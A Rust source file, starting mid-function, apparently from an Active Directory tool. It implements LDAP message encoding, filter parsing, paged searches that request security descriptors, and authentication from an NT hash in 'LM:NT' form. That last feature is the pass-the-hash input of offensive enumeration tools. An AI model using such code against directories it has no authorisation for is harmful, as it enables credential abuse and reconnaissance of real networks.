    for b in buf {
        out.push(ABC[(b as usize) % ABC.len()] as char);
    }
    out
}

pub fn escape_filter(s: &str) -> String {
    let mut out = String::new();
    for c in s.chars() {
        match c {
            '*' => out.push_str("\\2a"),
            '(' => out.push_str("\\28"),
            ')' => out.push_str("\\29"),
            '\\' => out.push_str("\\5c"),
            '\0' => out.push_str("\\00"),
            _ => out.push(c),
        }
    }
    out
}

fn split_args(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut quote = None;
    for c in line.chars() {
        match (quote, c) {
            (None, '"' | '\'') => quote = Some(c),
            (Some(q), c) if c == q => quote = None,
            (None, ' ' | '\t') => {
                if !cur.is_empty() {
                    out.push(std::mem::take(&mut cur));
                }
            }
            (_, c) => cur.push(c),
        }
    }
    if !cur.is_empty() {
        out.push(cur);
    }
    out
}

fn parse_search_entry(val: &[u8]) -> Option<LdapEntry> {
    let fields = crate::der::seq_children(val).ok()?;
    let dn = String::from_utf8_lossy(&fields.first()?.1).into_owned();
    let attrs_seq = fields.get(1).map(|(_, v)| v.as_slice()).unwrap_or(&[]);
    let mut attrs = Vec::new();
    let mut raw = Vec::new();
    if let Ok(list) = crate::der::seq_children(attrs_seq) {
        for (_, attr) in list {
            if let Ok(parts) = crate::der::seq_children(&attr) {
                if parts.len() < 2 {
                    continue;
                }
                let name = String::from_utf8_lossy(&parts[0].1).into_owned();
                let mut texts = Vec::new();
                let mut bins = Vec::new();
                if let Ok(vals) = crate::der::seq_children(&parts[1].1) {
                    for (_, v) in vals {
                        bins.push(v.clone());
                        texts.push(String::from_utf8_lossy(&v).into_owned());
                    }
                }
                raw.push((name.clone(), bins));
                attrs.push((name, texts));
            }
        }
    }
    Some(LdapEntry { dn, attrs, raw })
}

fn result_parts(op: &[u8]) -> (i64, String) {
    let code = result_code(op);
    let Ok(fields) = crate::der::seq_children(op) else {
        return (code, String::new());
    };
    let strings: Vec<String> = fields
        .iter()
        .filter(|(t, _)| *t == 0x04)
        .map(|(_, v)| String::from_utf8_lossy(v).into_owned())
        .collect();
    let diag = strings.get(1).cloned().unwrap_or_default();
    (code, diag)
}

fn paging_cookie(controls_body: &[u8]) -> Vec<u8> {
    let Ok(controls) = crate::der::seq_children(controls_body) else {
        return Vec::new();
    };
    for (tag, val) in controls {
        if tag != 0x30 {
            continue;
        }
        let Ok(parts) = crate::der::seq_children(&val) else {
            continue;
        };
        let oid = parts
            .iter()
            .find(|(t, _)| *t == 0x04)
            .map(|(_, v)| String::from_utf8_lossy(v).into_owned())
            .unwrap_or_default();
        if oid != "1.2.840.113556.1.4.319" {
            continue;
        }
        let Some((_, value)) = parts.iter().rev().find(|(t, _)| *t == 0x04) else {
            continue;
        };
        let Ok((0x30, inner, _)) = tlv(value) else {
            continue;
        };
        let Ok(inner_parts) = crate::der::seq_children(inner) else {
            continue;
        };
        if let Some((_, cookie)) = inner_parts.iter().find(|(t, _)| *t == 0x04) {
            return cookie.clone();
        }
    }
    Vec::new()
}

fn ldap_controls(query_sd: bool, cookie: &[u8]) -> Vec<u8> {
    let mut controls = Vec::new();
    if query_sd {
        let value = der_seq(&[der_int(5)]);
        controls.extend(der_seq(&[
            der_ldap_string("1.2.840.113556.1.4.801"),
            der_bool(true),
            der_octet_string(&value),
        ]));
    }
    let page = der_seq(&[der_int(200), der_octet_string(cookie)]);
    controls.extend(der_seq(&[
        der_ldap_string("1.2.840.113556.1.4.319"),
        der_bool(false),
        der_octet_string(&page),
    ]));
    controls
}

fn parse_bind_response(frame: &[u8]) -> Result<(i64, String, Vec<u8>)> {
    let (_, body, _) = tlv(frame)?;
    let fields = crate::der::seq_children(body)?;
    let op = fields
        .iter()
        .find(|(t, _)| *t == 0x61)
        .map(|(_, v)| v.as_slice())
        .unwrap_or(&[]);
    let (code, diag) = result_parts(op);
    let parts = crate::der::seq_children(op).unwrap_or_default();
    let creds = if let Some((_, v)) = parts.iter().find(|(t, _)| *t == 0x87) {
        v.clone()
    } else if let Some((_, v)) = parts.iter().find(|(t, _)| *t == 0xa7) {
        if let Ok((0x04, inner, _)) = tlv(v) {
            inner.to_vec()
        } else {
            v.clone()
        }
    } else {
        Vec::new()
    };
    Ok((code, diag, creds))
}

pub fn parse_nt_hash(hashes: Option<&str>) -> Result<Option<Vec<u8>>> {
    let Some(hashes) = hashes else {
        return Ok(None);
    };
    let nt = hashes.rsplit_once(':').map(|(_, nt)| nt).unwrap_or(hashes);
    let bytes = hex::decode(nt.trim()).map_err(|_| Error::msg("invalid NT hash"))?;
    if bytes.len() != 16 {
        return Err(Error::msg("NT hash must be 32 hex characters"));
    }
    Ok(Some(bytes))
}

fn ber_message_len(data: &[u8]) -> Option<usize> {
    if data.len() < 2 {
        return None;
    }
    let b = data[1];
    if b < 0x80 {
        return Some(2 + b as usize);
    }
    let n = (b & 0x7f) as usize;
    if n == 0 || n > 4 || data.len() < 2 + n {
        return None;
    }
    let mut len = 0usize;
    for i in 0..n {
        len = (len << 8) | data[2 + i] as usize;
    }
    Some(2 + n + len)
}

fn result_code(op: &[u8]) -> i64 {
    let inner = if op.first() == Some(&0x30) {
        tlv(op).map(|(_, v, _)| v.to_vec()).unwrap_or_else(|_| op.to_vec())
    } else {
        op.to_vec()
    };
    let Ok(fields) = crate::der::seq_children(&inner) else {
        return 0;
    };
    let Some((tag, v)) = fields.first() else {
        return 0;
    };
    if *tag == 0x0a || *tag == 0x02 {
        let mut n = 0i64;
        for b in v {
            n = (n << 8) | *b as i64;
        }
        n
    } else {
        0
    }
}

fn utf8_printable(data: &[u8]) -> Option<String> {
    let s = String::from_utf8_lossy(data);
    let start = s.find("u:").or_else(|| s.find("dn:"))?;
    let rest = &s[start..];
    let end = rest.find(|c: char| c.is_control()).unwrap_or(rest.len());
    Some(rest[..end].to_string())
}

fn find_octet_after_oid(data: &[u8], oid: &[u8]) -> Option<String> {
    let _ = oid;
    utf8_printable(data)
}

fn ldap_message(id: i32, op: &[u8]) -> Vec<u8> {
    der_seq(&[der_int(id), op.to_vec()])
}

fn der_int(n: i32) -> Vec<u8> {
    yasna::construct_der(|w| w.write_i32(n))
}

fn der_enum(n: u8) -> Vec<u8> {
    vec![0x0a, 0x01, n]
}

fn der_bool(v: bool) -> Vec<u8> {
    vec![0x01, 0x01, if v { 0xff } else { 0x00 }]
}

fn der_ldap_string(s: &str) -> Vec<u8> {
    der_octet_string(s.as_bytes())
}

fn der_ldap_oid(oid: &str) -> Vec<u8> {
    let arcs: Vec<u64> = oid.split('.').filter_map(|p| p.parse().ok()).collect();
    yasna::construct_der(|w| {
        w.write_oid(&yasna::models::ObjectIdentifier::from_slice(&arcs));
    })
}

fn der_app_raw(n: u8, inner: &[u8]) -> Vec<u8> {
    let mut out = vec![0x60 | n];
    out.extend(encode_length(inner.len()));
    out.extend(inner);
    out
}

fn der_set_raw(parts: &[Vec<u8>]) -> Vec<u8> {
    let mut body: Vec<u8> = Vec::new();
    for p in parts {
        body.extend(p);
    }
    let mut out = vec![0x31];
    out.extend(encode_length(body.len()));
    out.extend(body);
    out
}

fn parse_filter(filter: &str) -> Result<Vec<u8>> {
    let f = filter.trim();
    if let Some(inner) = f.strip_prefix("(|").and_then(|s| s.strip_suffix(')')) {
        let parts = split_top_filters(inner);
        let ders: Result<Vec<_>> = parts.iter().map(|p| parse_filter(p)).collect();
        return Ok(context_constructed(1, &ders?));
    }
    if let Some(inner) = f.strip_prefix("(&").and_then(|s| s.strip_suffix(')')) {
        let parts = split_top_filters(inner);
        let ders: Result<Vec<_>> = parts.iter().map(|p| parse_filter(p)).collect();
        return Ok(context_constructed(0, &ders?));
    }
    if let Some(rest) = f.strip_prefix('(').and_then(|s| s.strip_suffix(')')) {
        if let Some((attr, val)) = rest.split_once('=') {
            if val == "*" {
                return Ok(context_primitive(7, attr.as_bytes()));
            }
            let (attr, rule, val) = if let Some((a, r)) = attr.split_once(':') {
                let rule = r.trim_end_matches(':');
                (a, Some(rule), val)
            } else {
                (attr, None, val)
            };
            let value = unescape_filter(val)?;
            if let Some(rule) = rule {
                // extensible match [9] SEQUENCE { matchingRule [1], type [2], matchValue [3] }
                let seq = der_seq(&[
                    context_primitive(1, rule.as_bytes()),
                    context_primitive(2, attr.as_bytes()),
                    context_primitive(3, &value),
                ]);
                return Ok(context_constructed(9, &[seq]));
            }
            let seq = der_seq(&[der_ldap_string(attr), der_octet_string(&value)]);
            return Ok(context_constructed(3, &[seq]));
        }
    }
    Err(Error::Parse(format!("bad LDAP filter {filter}")))
}

fn unescape_filter(s: &str) -> Result<Vec<u8>> {
    let bytes = s.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'\\' {
            if i + 2 >= bytes.len() {
                return Err(Error::Parse(format!("bad LDAP filter escape in {s}")));
            }
            let hex = std::str::from_utf8(&bytes[i + 1..i + 3])
                .map_err(|_| Error::Parse(format!("bad LDAP filter escape in {s}")))?;
            let byte = u8::from_str_radix(hex, 16)
                .map_err(|_| Error::Parse(format!("bad LDAP filter escape in {s}")))?;
            out.push(byte);
            i += 3;
        } else {
            out.push(bytes[i]);
            i += 1;
        }
    }
    Ok(out)
}

fn split_top_filters(s: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut depth = 0;
    let mut start = 0;
    for (i, c) in s.char_indices() {
        match c {
            '(' => {
                if depth == 0 {
                    start = i;
                }
                depth += 1;
            }
            ')' => {
                depth -= 1;
                if depth == 0 {
                    out.push(s[start..=i].to_string());
                }
            }
            _ => {}
        }
    }
    out
}

fn context_primitive(n: u8, data: &[u8]) -> Vec<u8> {
    let mut out = vec![0x80 | n];
    out.extend(encode_length(data.len()));
    out.extend(data);
    out
}

fn context_constructed(n: u8, parts: &[Vec<u8>]) -> Vec<u8> {
    let mut body: Vec<u8> = Vec::new();
    for p in parts {
        body.extend(p);
    }
    let mut out = vec![0xa0 | n];
    out.extend(encode_length(body.len()));
    out.extend(body);
    out
}

fn read_ber(stream: &mut impl Read) -> Result<Vec<u8>> {
    let mut tag = [0u8; 1];
    stream.read_exact(&mut tag).map_err(|e| Error::msg(format!("LDAP read: {e}")))?;
    let mut lb = [0u8; 1];
    stream.read_exact(&mut lb).map_err(|e| Error::msg(format!("LDAP read: {e}")))?;
    let (len, extra) = if lb[0] < 0x80 {
        (lb[0] as usize, Vec::new())
    } else {
        let n = (lb[0] & 0x7f) as usize;
        let mut extra = vec![0u8; n];
        stream.read_exact(&mut extra).map_err(|e| Error::msg(format!("LDAP read: {e}")))?;
        let mut len = 0usize;
        for b in &extra {
            len = (len << 8) | *b as usize;
        }
        (len, extra)
    };
    let mut body = vec![0u8; len];
    stream.read_exact(&mut body).map_err(|e| Error::msg(format!("LDAP read: {e}")))?;
    let mut out = vec![tag[0], lb[0]];
    out.extend(extra);
    out.extend(body);
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::parse_filter;

    #[test]
    fn equality_filter_unescapes_binary_sid() {
        let der = parse_filter(r"(objectSid=\01\05\00\00\00\00\00\05)").unwrap();
        let needle = [0x01u8, 0x05, 0x00, 0x00, 0x00, 0x00, 0x00, 0x05];
        assert!(
            der.windows(needle.len()).any(|w| w == needle),
            "objectSid filter kept the escaped text"
        );
    }
}
